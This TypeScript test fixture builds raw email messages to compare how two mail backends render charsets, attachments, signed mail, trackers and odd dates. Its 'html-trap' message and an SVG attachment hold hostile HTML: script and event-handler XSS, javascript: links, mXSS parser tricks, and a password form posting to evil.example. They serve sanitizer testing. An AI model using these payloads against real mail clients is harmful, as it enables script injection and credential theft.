// The messages of the render differential: every .eml of lab/fixtures, the lab's big attachment, and
// the hard cases below. Built in code so that the repository holds no binary and every byte is
// explained. The same bytes go to both mailboxes; each message has its own Message-ID, which is how
// the two backends' rows are paired.
import { createHash } from 'node:crypto';
import { readdir, readFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';

export type CorpusMessage = { name: string; messageId: string; raw: Buffer };

const DOMAIN = 'render.plimail.test';
export const renderMessageId = (name: string) => `<${name}@${DOMAIN}>`;

/** A byte string: `Buffer.from(s, 'latin1')` keeps each code unit below 256 as one byte. */
const bytes = (s: string) => Buffer.from(s, 'latin1');
const utf8 = (s: string) => Buffer.from(s, 'utf8');

/**
 * Encoder for a single-byte charset, built by inverting the platform's decoder (WHATWG encodings):
 * Node ships decoders for koi8-r, windows-1251 and the others, but no encoder.
 */
export function singleByte(charset: string, text: string): Buffer {
  const dec = new TextDecoder(charset);
  const table = new Map<string, number>();
  for (let b = 0; b < 256; b++) {
    const ch = dec.decode(Uint8Array.of(b));
    if (!table.has(ch)) table.set(ch, b);
  }
  return Buffer.from(
    [...text].map((ch) => {
      const b = table.get(ch);
      if (b === undefined) throw new Error(`${charset} cannot encode ${JSON.stringify(ch)}`);
      return b;
    }),
  );
}

/** RFC 2047 B encoded-word of bytes already in `charset`. */
const encodedWord = (charset: string, raw: Buffer) => `=?${charset}?B?${raw.toString('base64')}?=`;

/** Deterministic pseudo-random bytes: the same corpus on every run, so sizes and hashes match. */
export function noise(length: number, seed: string): Buffer {
  const out = Buffer.alloc(length);
  let block = createHash('sha256').update(seed).digest();
  for (let i = 0; i < length; i += block.length) {
    block.copy(out, i);
    block = createHash('sha256').update(block).digest();
  }
  return out;
}

const b64lines = (b: Buffer) => b.toString('base64').replace(/(.{76})/g, '$1\r\n');

/** A 1x1 transparent PNG. */
const PIXEL = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==',
  'base64',
);

type Head = { from?: string; subject?: Buffer | string; date?: string | null; extra?: (string | Buffer)[] };

/** Headers then a blank line then the body, joined with CRLF, byte for byte. */
function message(name: string, head: Head, contentHeaders: (string | Buffer)[], body: Buffer | string) {
  const lines: (string | Buffer)[] = [
    `From: ${head.from ?? 'Render Sender <sender@render.plimail.test>'}`,
    'To: Lab <lab@lab.test>',
    Buffer.concat([
      bytes('Subject: '),
      Buffer.isBuffer(head.subject) ? head.subject : utf8(head.subject ?? name),
    ]),
    ...(head.date === null ? [] : [`Date: ${head.date ?? 'Tue, 02 Dec 2025 09:00:00 +0000'}`]),
    `Message-ID: ${renderMessageId(name)}`,
    'MIME-Version: 1.0',
    ...(head.extra ?? []),
    ...contentHeaders,
    '',
  ];
  const headerBytes = Buffer.concat(lines.flatMap((l) => [Buffer.isBuffer(l) ? l : utf8(l), bytes('\r\n')]));
  return {
    name,
    messageId: renderMessageId(name),
    raw: Buffer.concat([headerBytes, Buffer.isBuffer(body) ? body : utf8(body)]),
  };
}

const crlf = (s: string) => s.replace(/\r?\n/g, '\r\n');

/** multipart body from parts that already carry their headers. */
function multipart(boundary: string, parts: (string | Buffer)[]): Buffer {
  const chunks: Buffer[] = [];
  for (const p of parts) {
    chunks.push(bytes(`--${boundary}\r\n`), Buffer.isBuffer(p) ? p : utf8(crlf(p)), bytes('\r\n'));
  }
  chunks.push(bytes(`--${boundary}--\r\n`));
  return Buffer.concat(chunks);
}

/** The hard cases: charsets, raw 8-bit, hostile HTML, trackers, cid, S/MIME and PGP, sizes, dates. */
export function hardCases(): CorpusMessage[] {
  const cases: CorpusMessage[] = [];
  const add = (m: CorpusMessage) => cases.push(m);

  // ---- Charsets -------------------------------------------------------------------------------
  // ISO-2022-JP (7-bit with escapes): "日本語のメール" in the subject and the body.
  const jis = bytes('\x1b$BF|K\\8l$N%a!<%k\x1b(B');
  add(
    message(
      'iso-2022-jp',
      { subject: encodedWord('ISO-2022-JP', jis) },
      ['Content-Type: text/plain; charset=ISO-2022-JP', 'Content-Transfer-Encoding: 7bit'],
      Buffer.concat([jis, bytes('\r\n')]),
    ),
  );
  // KOI8-R body, windows-1251 subject: "Привет, мир".
  add(
    message(
      'koi8-r',
      {
        subject: encodedWord('windows-1251', singleByte('windows-1251', 'Привет, мир')),
        from: `${encodedWord('KOI8-R', singleByte('koi8-r', 'Иван'))} <ivan@render.plimail.test>`,
      },
      ['Content-Type: text/plain; charset=KOI8-R', 'Content-Transfer-Encoding: 8bit'],
      Buffer.concat([singleByte('koi8-r', 'Привет, мир. Ёлка и щука.'), bytes('\r\n')]),
    ),
  );
  // GBK (declared as gb2312, as Chinese mailers often do): "中文邮件".
  add(
    message(
      'gb2312-labelled-gbk',
      { subject: encodedWord('GB2312', bytes('\xd6\xd0\xce\xc4\xd3\xca\xbc\xfe')) },
      ['Content-Type: text/plain; charset=gb2312', 'Content-Transfer-Encoding: base64'],
      `${bytes('\xd6\xd0\xce\xc4\xd3\xca\xbc\xfe\r\n').toString('base64')}\r\n`,
    ),
  );
  // Shift_JIS HTML, Big5 and EUC-KR text in one multipart/mixed.
  add(
    message(
      'cjk-mixed',
      { subject: encodedWord('Shift_JIS', bytes('\x93\xfa\x96\x7b')) },
      ['Content-Type: multipart/mixed; boundary="CJK"'],
      Buffer.concat([
        bytes(
          '--CJK\r\nContent-Type: text/html; charset=Shift_JIS\r\nContent-Transfer-Encoding: 8bit\r\n\r\n<p>',
        ),
        bytes('\x93\xfa\x96\x7b'),
        bytes(
          '</p>\r\n--CJK\r\nContent-Type: text/plain; charset=big5\r\nContent-Disposition: attachment; filename="big5.txt"\r\n\r\n',
        ),
        bytes('\xa4\xa4\xa4\xe5\r\n'),
        bytes('--CJK\r\nContent-Type: text/plain; charset=euc-kr\r\nContent-Disposition: inline\r\n\r\n'),
        bytes('\xc7\xd1\xb1\xb9\r\n'),
        bytes('--CJK--\r\n'),
      ]),
    ),
  );
  // ISO-8859-2 quoted-printable, subject in Q with underscores: "Zażółć gęślą jaźń".
  add(
    message(
      'iso-8859-2-qp',
      {
        subject: `=?ISO-8859-2?Q?${[...singleByte('iso-8859-2', 'Zażółć gęślą jaźń')].map((b) => (b === 0x20 ? '_' : b < 0x80 && b !== 0x3d && b !== 0x3f && b !== 0x5f ? String.fromCharCode(b) : `=${b.toString(16).toUpperCase().padStart(2, '0')}`)).join('')}?=`,
      },
      ['Content-Type: text/plain; charset=iso-8859-2', 'Content-Transfer-Encoding: quoted-printable'],
      `${[...singleByte('iso-8859-2', 'Zażółć gęślą jaźń')].map((b) => (b < 0x80 && b !== 0x3d ? String.fromCharCode(b) : `=${b.toString(16).toUpperCase().padStart(2, '0')}`)).join('')}\r\n`,
    ),
  );
  // Raw 8-bit with no charset at all: UTF-8 bytes in a text/plain without a charset parameter.
  add(
    message(
      '8bit-no-charset-utf8',
      { subject: 'No charset, UTF-8 bytes' },
      ['Content-Type: text/plain', 'Content-Transfer-Encoding: 8bit'],
      utf8('Déjà vu, naïve café, 東京.\r\n'),
    ),
  );
  // Raw 8-bit, no Content-Type at all, Latin-1 bytes (old mailers).
  add(
    message(
      '8bit-no-content-type-latin1',
      { subject: 'No content type, Latin-1 bytes' },
      [],
      bytes('Gr\xfc\xdfe aus Z\xfcrich, \xe0 bient\xf4t.\r\n'),
    ),
  );
  // Declared us-ascii, but the body is UTF-8.
  add(
    message(
      'mislabelled-us-ascii',
      { subject: 'Declared us-ascii, carries UTF-8' },
      ['Content-Type: text/plain; charset=us-ascii', 'Content-Transfer-Encoding: 8bit'],
      utf8('Ünïcödé in a us-ascii part.\r\n'),
    ),
  );
  // Outlook labels windows-1252 text iso-8859-1: C1 bytes (0x80-0x9F) are windows-1252 punctuation (#406).
  add(
    message(
      'iso-8859-1-c1-qp',
      { subject: 'iso-8859-1 label, windows-1252 bytes, quoted-printable' },
      ['Content-Type: text/plain; charset=iso-8859-1', 'Content-Transfer-Encoding: quoted-printable'],
      'J=92ai re=E7u ton message =96 =93merci=94 =85 =80=33.\r\n',
    ),
  );
  add(
    message(
      'iso-8859-1-c1-8bit',
      { subject: 'iso-8859-1 label, windows-1252 bytes, 8bit' },
      ['Content-Type: text/plain; charset=ISO-8859-1', 'Content-Transfer-Encoding: 8bit'],
      bytes('J\x92ai re\xe7u ton message \x96 \x93merci\x94 \x85 \x803.\r\n'),
    ),
  );
  add(
    message(
      'us-ascii-c1-8bit',
      { subject: 'us-ascii label, windows-1252 bytes' },
      ['Content-Type: text/plain; charset=us-ascii', 'Content-Transfer-Encoding: 8bit'],
      bytes('It\x92s \x93fine\x94 \x96 really\x85\r\n'),
    ),
  );
  // An unknown charset name with 8-bit bytes.
  add(
    message(
      'unknown-charset',
      { subject: 'Unknown charset' },
      ['Content-Type: text/plain; charset="x-made-up"', 'Content-Transfer-Encoding: 8bit'],
      bytes('Caf\xe9 \xe0 la carte.\r\n'),
    ),
  );
  // HTML without a MIME charset, the charset only in a <meta>.
  add(
    message(
      'html-meta-charset',
      { subject: 'Charset only in <meta>' },
      ['Content-Type: text/html', 'Content-Transfer-Encoding: 8bit'],
      Buffer.concat([
        bytes('<html><head><meta charset="windows-1252"></head><body><p>'),
        singleByte('windows-1252', '“Quoted” – €5'),
        bytes('</p></body></html>\r\n'),
      ]),
    ),
  );
  // RFC 6532: raw UTF-8 in the Subject and the From display name.
  add(
    message(
      'utf8-raw-headers',
      { subject: utf8('Ça marche: 日本 ✓'), from: 'Zoë Ålesund <zoe@render.plimail.test>' },
      ['Content-Type: text/plain; charset=utf-8'],
      'Raw UTF-8 headers.\r\n',
    ),
  );
  // A UTF-8 BOM at the start of the body, and a NUL byte in the middle (INV-14).
  add(
    message(
      'bom-and-nul',
      { subject: 'BOM and NUL' },
      ['Content-Type: text/plain; charset=utf-8', 'Content-Transfer-Encoding: 8bit'],
      Buffer.concat([
        bytes('\xef\xbb\xbf'),
        utf8('Starts with a BOM, has a NUL'),
        bytes('\x00'),
        utf8(' here.\r\n'),
      ]),
    ),
  );
  // Encoded words: adjacent words joined, a broken one, a word split in the middle of a UTF-8 sequence.
  add(
    message(
      'encoded-words-edge',
      {
        subject: '=?UTF-8?Q?caf=C3?= =?UTF-8?Q?=A9_cr=C3=A8me?= and =?UTF-8?B?not base64!?= =?utf-8?q?end?=',
        from: '"=?UTF-8?Q?Quoted_=C3=A9ncoded?=" <quoted@render.plimail.test>',
      },
      ['Content-Type: text/plain; charset=utf-8'],
      'Encoded words, the hard ones.\r\n',
    ),
  );
  // Long QP lines with soft breaks inside a multibyte sequence.
  add(
    message(
      'qp-soft-breaks',
      { subject: 'Quoted-printable soft breaks' },
      ['Content-Type: text/html; charset=utf-8', 'Content-Transfer-Encoding: quoted-printable'],
      '<p style=3D"color:#333">A long line that is broken by a soft break in the middle of =C3=\r\n=A9 and of a w=\r\nord, then =3D signs.</p>\r\n',
    ),
  );

  // ---- HTML -----------------------------------------------------------------------------------
  add(
    message(
      'html-trap',
      { subject: 'Hostile HTML' },
      ['Content-Type: text/html; charset=utf-8'],
      `<html><head><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/">
<script>alert(1)</script><style>body{background:url("javascript:alert(2)")} .x{behavior:url(x.htc)} p{width:expression(alert(3))}</style></head>
<body onload="alert(4)">
<p>Visible text <b>bold</b> <a href="javascript:alert(5)">js link</a> <a href=" JaVaScRiPt:alert(6)">spaced</a>
<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCg3KTwvc2NyaXB0Pg==">data link</a> <a href="https://ok.example/path?a=1&amp;b=2">ok link</a></p>
<img src="x" onerror="alert(8)"><iframe src="https://evil.example/frame"></iframe>
<form action="https://evil.example/steal"><input name="password" type="password"><button>Log in</button></form>
<object data="x.swf"></object><embed src="x.swf"><svg><script>alert(9)</script><a xlink:href="javascript:alert(10)"><text>svg</text></a></svg>
<math><mtext><table><mglyph><style><img src=x onerror=alert(11)></style></mglyph></table></mtext></math>
<noscript><p title="</noscript><img src=x onerror=alert(12)>">noscript</p></noscript>
<template><img src=x onerror=alert(13)></template>
<div style="position:fixed;top:0;left:0;width:100%;height:100%">overlay</div>
<table><tr><td>cell <i>unclosed<td>next</table>
<!--[if mso]><p>outlook only</p><![endif]-->
</body></html>
`,
    ),
  );
  // A newsletter: remote images, tracking pixels of known services, srcset, CSS backgrounds, http:.
  add(
    message(
      'newsletter-trackers',
      {
        subject: 'Weekly news',
        from: 'News <news@mailer.render.plimail.test>',
        extra: [
          'List-Unsubscribe: <https://mailer.example/unsub?u=1>, <mailto:unsub@mailer.example>',
          'List-Unsubscribe-Post: List-Unsubscribe=One-Click',
          'Precedence: bulk',
        ],
      },
      ['Content-Type: multipart/alternative; boundary="NEWS"'],
      multipart('NEWS', [
        'Content-Type: text/plain; charset=utf-8\n\nWeekly news, text version. https://news.example/read',
        `Content-Type: text/html; charset=utf-8

<html><head><style>.hero{background-image:url(https://cdn.news.example/hero.jpg)}</style></head><body>
<table width="600"><tr><td class="hero"><img src="https://cdn.news.example/logo.png" width="200" alt="Logo"></td></tr>
<tr><td><img src="http://cdn.news.example/insecure.png" alt="http image">
<img srcset="https://cdn.news.example/a.png 1x, https://cdn.news.example/a@2x.png 2x" src="https://cdn.news.example/a.png">
<img src="//cdn.news.example/protocol-relative.png">
<div style="background:url('https://cdn.news.example/bg.png')">background</div>
<p>Read the <a href="https://click.news.example/track?u=https%3A%2F%2Fnews.example%2Fpost">article</a>.</p></td></tr></table>
<img src="https://news.us1.list-manage.com/track/open.php?u=abc&amp;id=def" width="1" height="1" alt="">
<img src="https://www.google-analytics.com/collect?v=1&amp;tid=UA-1" width="1" height="1">
<img src="https://email.mg.news.example/o/eJx1" style="display:none">
<img src="https://cdn.news.example/open/images/real.png" alt="real image under /open/">
<img src="https://pixel.news.example/p.gif" width="0" height="0" border="0">
</body></html>`,
      ]),
    ),
  );
  // Dark mode: a prefers-color-scheme block, and a second email that says it is light only.
  add(
    message(
      'dark-mode',
      { subject: 'Dark mode CSS' },
      ['Content-Type: text/html; charset=utf-8'],
      '<html><head><meta name="color-scheme" content="light dark"><style>body{color:#000;background:#fff}@media (prefers-color-scheme: dark){body{color:#eee;background:#111}.logo{filter:invert(1)}}</style></head><body><p class="logo">Dark aware</p></body></html>\r\n',
    ),
  );
  add(
    message(
      'light-only',
      { subject: 'Light only' },
      ['Content-Type: text/html; charset=utf-8'],
      '<html><head><meta name="color-scheme" content="only light"><meta name="supported-color-schemes" content="light"></head><body><p>Light only</p></body></html>\r\n',
    ),
  );
  // Text only, with characters that must be escaped if turned into HTML, quotes and a signature.
  add(
    message(
      'text-only-snippet',
      { subject: 'Text only, snippet' },
      ['Content-Type: text/plain; charset=utf-8'],
      '\r\n\r\n   Hello <team> & "friends",\r\n\r\nThe first real line of the message, long enough to fill a snippet past a hundred characters easily, yes.\r\n\r\n> On Monday someone wrote:\r\n> quoted line\r\n\r\n-- \r\nSignature line\r\n',
    ),
  );
  // multipart/alternative whose text part is empty.
  add(
    message(
      'alt-empty-text',
      { subject: 'Alternative with an empty text part' },
      ['Content-Type: multipart/alternative; boundary="ALT"'],
      multipart('ALT', [
        'Content-Type: text/plain; charset=utf-8\n\n',
        'Content-Type: text/html; charset=utf-8\n\n<div>Only the HTML says something.</div>',
      ]),
    ),
  );

  // ---- Inline images (cid) --------------------------------------------------------------------
  const png = b64lines(PIXEL);
  add(
    message(
      'cid-related',
      { subject: 'cid images' },
      ['Content-Type: multipart/related; boundary="REL"; type="text/html"'],
      multipart('REL', [
        `Content-Type: text/html; charset=utf-8

<p>Case differs: <img src="cid:Logo@Render.Test"> encoded: <img src="cid:img%201@render.test"> missing: <img src="cid:nowhere@render.test"> svg: <img src="cid:vector@render.test"> by location: <img src="banner.png"></p>`,
        `Content-Type: image/png\nContent-Transfer-Encoding: base64\nContent-ID: <logo@render.test>\nContent-Disposition: inline; filename="logo.png"\n\n${png}`,
        `Content-Type: image/png\nContent-Transfer-Encoding: base64\nContent-ID: <img 1@render.test>\n\n${png}`,
        `Content-Type: image/svg+xml\nContent-ID: <vector@render.test>\nContent-Disposition: inline; filename="vector.svg"\n\n<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"><script>alert(1)</script></svg>`,
        `Content-Type: image/png\nContent-Transfer-Encoding: base64\nContent-Location: banner.png\n\n${png}`,
        `Content-Type: image/png\nContent-Transfer-Encoding: base64\nContent-ID: <unreferenced@render.test>\nContent-Disposition: inline; filename="unreferenced.png"\n\n${png}`,
      ]),
    ),
  );
  // A large inline image (300 KiB, above the old backend's 256 KiB fitting threshold): random bytes
  // in a PNG wrapper are not a decodable image, so neither side can shrink it.
  add(
    message(
      'cid-large',
      { subject: 'Large inline image' },
      ['Content-Type: multipart/related; boundary="BIGREL"'],
      multipart('BIGREL', [
        'Content-Type: text/html; charset=utf-8\n\n<p>Large inline image: <img src="cid:large@render.test" width="600"></p>',
        `Content-Type: image/png\nContent-Transfer-Encoding: base64\nContent-ID: <large@render.test>\n\n${b64lines(Buffer.concat([PIXEL.subarray(0, 16), noise(300 * 1024, 'cid-large')]))}`,
      ]),
    ),
  );

  // ---- Attachments ----------------------------------------------------------------------------
  add(
    message(
      'attachment-names',
      { subject: 'Attachment names' },
      ['Content-Type: multipart/mixed; boundary="ATT"'],
      multipart('ATT', [
        'Content-Type: text/plain; charset=utf-8\n\nFour attachments.',
        `Content-Type: application/pdf; name="=?UTF-8?Q?r=C3=A9sum=C3=A9.pdf?="\nContent-Disposition: attachment; filename*=UTF-8''r%C3%A9sum%C3%A9.pdf\nContent-Transfer-Encoding: base64\n\n${b64lines(noise(2048, 'pdf'))}`,
        `Content-Type: application/octet-stream; name="only-in-content-type.bin"\nContent-Transfer-Encoding: base64\n\n${b64lines(noise(100, 'bin'))}`,
        `Content-Type: application/vnd.ms-excel\nContent-Disposition: ATTACHMENT\nContent-Transfer-Encoding: base64\n\n${b64lines(noise(10, 'xls'))}`,
        `Content-Type: text/csv; charset=iso-8859-1; name="=?ISO-8859-1?Q?donn=E9es.csv?="\nContent-Disposition: attachment; filename*0*=iso-8859-1''donn%E9es; filename*1=".csv"\n\na;b\n1;2`,
      ]),
    ),
  );
  // A forwarded message as message/rfc822.
  add(
    message(
      'forwarded-rfc822',
      { subject: 'Fwd: the original' },
      ['Content-Type: multipart/mixed; boundary="FWD"'],
      multipart('FWD', [
        'Content-Type: text/plain; charset=utf-8\n\nSee the forwarded message.',
        'Content-Type: message/rfc822\nContent-Disposition: attachment; filename="original.eml"\n\nFrom: Original <original@render.plimail.test>\nTo: someone@render.plimail.test\nSubject: =?UTF-8?Q?The_original_=E2=9C=93?=\nDate: Mon, 01 Dec 2025 08:00:00 +0000\nMessage-ID: <inner-original@render.plimail.test>\nContent-Type: text/plain; charset=utf-8\n\nInner body.',
      ]),
    ),
  );
  // Sender differs from From (on behalf of).
  add(
    message(
      'sender-differs',
      {
        subject: 'On behalf of',
        from: 'Boss <boss@render.plimail.test>',
        extra: [
          'Sender: Assistant <assistant@render.plimail.test>',
          'Reply-To: Desk <desk@render.plimail.test>',
          'Cc: =?UTF-8?Q?Ren=C3=A9e?= <renee@render.plimail.test>, plain@render.plimail.test',
        ],
      },
      ['Content-Type: text/plain; charset=utf-8'],
      'Sent by the assistant.\r\n',
    ),
  );

  // ---- S/MIME and PGP (V1.1: the new backend leaves pgp null; the old one fills it) -----------
  add(
    message(
      'smime-signed',
      { subject: 'S/MIME signed' },
      [
        'Content-Type: multipart/signed; protocol="application/pkcs7-signature"; micalg=sha-256; boundary="SIG"',
      ],
      multipart('SIG', [
        'Content-Type: text/plain; charset=utf-8\n\nThis message is signed with S/MIME.',
        `Content-Type: application/pkcs7-signature; name="smime.p7s"\nContent-Transfer-Encoding: base64\nContent-Disposition: attachment; filename="smime.p7s"\n\n${b64lines(noise(1200, 'p7s'))}`,
      ]),
    ),
  );
  add(
    message(
      'smime-encrypted',
      { subject: 'S/MIME encrypted' },
      [
        'Content-Type: application/pkcs7-mime; smime-type=enveloped-data; name="smime.p7m"',
        'Content-Transfer-Encoding: base64',
        'Content-Disposition: attachment; filename="smime.p7m"',
      ],
      `${b64lines(noise(3000, 'p7m'))}\r\n`,
    ),
  );
  add(
    message(
      'pgp-mime-signed',
      { subject: 'PGP/MIME signed' },
      [
        'Content-Type: multipart/signed; micalg=pgp-sha256; protocol="application/pgp-signature"; boundary="PGPSIG"',
      ],
      multipart('PGPSIG', [
        'Content-Type: text/plain; charset=utf-8\n\nThis message is signed with PGP/MIME.',
        'Content-Type: application/pgp-signature; name="signature.asc"\nContent-Disposition: attachment; filename="signature.asc"\n\n-----BEGIN PGP SIGNATURE-----\n\niQEzBAEBCAAdFiEEfakefakefakefakefakefakefakefakeFAmAAAAAACgkQfakefake\n=abcd\n-----END PGP SIGNATURE-----',
      ]),
    ),
  );
  add(
    message(
      'pgp-mime-encrypted',
      { subject: 'PGP/MIME encrypted' },
      ['Content-Type: multipart/encrypted; protocol="application/pgp-encrypted"; boundary="PGPENC"'],
      multipart('PGPENC', [
        'Content-Type: application/pgp-encrypted\nContent-Description: PGP/MIME version identification\n\nVersion: 1',
        'Content-Type: application/octet-stream; name="encrypted.asc"\nContent-Disposition: inline; filename="encrypted.asc"\n\n-----BEGIN PGP MESSAGE-----\n\nhQEMA1fakefakefakeAQf/fakefakefakefakefakefakefakefakefakefakefake\n=wxyz\n-----END PGP MESSAGE-----',
      ]),
    ),
  );
  add(
    message(
      'pgp-inline',
      { subject: 'Inline PGP' },
      ['Content-Type: text/plain; charset=utf-8'],
      '-----BEGIN PGP MESSAGE-----\r\n\r\nhQEMA1fakefakefakeAQf/fakefakefakefakefakefakefakefake\r\n=wxyz\r\n-----END PGP MESSAGE-----\r\n',
    ),
  );

  // ---- Size -----------------------------------------------------------------------------------
  // About 2 MB of HTML: a long table, as large reports and some newsletters are.
  const rows = Array.from(
    { length: 12000 },
    (_, i) =>
      `<tr><td>${i}</td><td>Row ${i} of a very large report, ünïcödé</td><td style="color:#${(i % 4096).toString(16).padStart(3, '0')}">${'x'.repeat(80)}</td></tr>`,
  ).join('\n');
  add(
    message(
      'huge-html',
      { subject: 'Two megabytes of HTML' },
      ['Content-Type: text/html; charset=utf-8', 'Content-Transfer-Encoding: 8bit'],
      `<html><body><p>Start of a huge report.</p><table>${rows}</table><p>End of the huge report.</p></body></html>\r\n`,
    ),
  );

  // ---- Dates ----------------------------------------------------------------------------------
  add(
    message(
      'date-missing',
      { subject: 'No Date header', date: null },
      ['Content-Type: text/plain; charset=utf-8'],
      'No Date header at all.\r\n',
    ),
  );
  add(
    message(
      'date-two-digit-year',
      { subject: 'Two-digit year, obsolete zone', date: '2 Dec 25 10:00:00 EST' },
      ['Content-Type: text/plain; charset=utf-8'],
      'Obsolete date syntax.\r\n',
    ),
  );
  add(
    message(
      'date-offset',
      { subject: 'Half-hour offset, comment', date: 'Tue, 2 Dec 2025 15:30:00 +0530 (IST)' },
      ['Content-Type: text/plain; charset=utf-8'],
      'Offset +0530 with a comment.\r\n',
    ),
  );
  add(
    message(
      'date-garbage',
      { subject: 'Unparseable date', date: 'sometime last week' },
      ['Content-Type: text/plain; charset=utf-8'],
      'The Date header is not a date.\r\n',
    ),
  );
  add(
    message(
      'date-future',
      { subject: 'Date in the future', date: 'Fri, 01 Jan 2100 00:00:00 +0000' },
      ['Content-Type: text/plain; charset=utf-8'],
      'From the future.\r\n',
    ),
  );
  add(
    message(
      'subject-missing-and-long',
      { subject: `${'Very long subject '.repeat(60).trim()}`, from: 'no-name@render.plimail.test' },
      ['Content-Type: text/plain; charset=utf-8'],
      'A very long subject, and a From without a display name.\r\n',
    ),
  );

  return cases;
}

const fixturesDir = fileURLToPath(new URL('../../../../lab/fixtures/', import.meta.url));

/** Bare LF to CRLF, byte-safe (as lab/src/seed.ts does for the same files). */
function toCrlf(raw: Buffer): Buffer {
  const out: number[] = [];
  for (let i = 0; i < raw.length; i++) {
    const b = raw[i] as number;
    if (b === 0x0a && raw[i - 1] !== 0x0d) out.push(0x0d);
    out.push(b);
  }
  return Buffer.from(out);
}

/** The Message-ID header of a raw message, as written (`<x@y>`), or null. */
export function messageIdOf(raw: Buffer): string | null {
  const head = raw.subarray(0, Math.max(0, raw.indexOf('\r\n\r\n')) || raw.length).toString('latin1');
  const m = /^message-id:\s*(<[^>\r\n]+>)/im.exec(head);
  return m?.[1] ?? null;
}

/**
 * The lab's own corpus (lab/fixtures, read here rather than through @plimail/lab so that the big
 * attachment is the same bytes on both sides) and a 5 MB attachment of fixed bytes.
 */
export async function labCases(bigAttachmentBytes = 5 * 1024 * 1024): Promise<CorpusMessage[]> {
  const names = (await readdir(fixturesDir)).filter((n) => n.endsWith('.eml')).sort();
  const out: CorpusMessage[] = [];
  for (const file of names) {
    const raw = toCrlf(await readFile(fixturesDir + file));
    const messageId = messageIdOf(raw);
    if (messageId) out.push({ name: `lab/${file.replace(/\.eml$/, '')}`, messageId, raw });
  }
  out.push(
    message(
      'big-attachment',
      { subject: 'Five megabyte attachment' },
      ['Content-Type: multipart/mixed; boundary="BIG"'],
      multipart('BIG', [
        'Content-Type: text/plain; charset=utf-8\n\nSee the attachment.',
        `Content-Type: application/octet-stream; name="blob.bin"\nContent-Disposition: attachment; filename="blob.bin"\nContent-Transfer-Encoding: base64\n\n${b64lines(noise(bigAttachmentBytes, 'big'))}`,
      ]),
    ),
  );
  return out;
}

export async function renderCorpus(): Promise<CorpusMessage[]> {
  return [...(await labCases()), ...hardCases()];
}
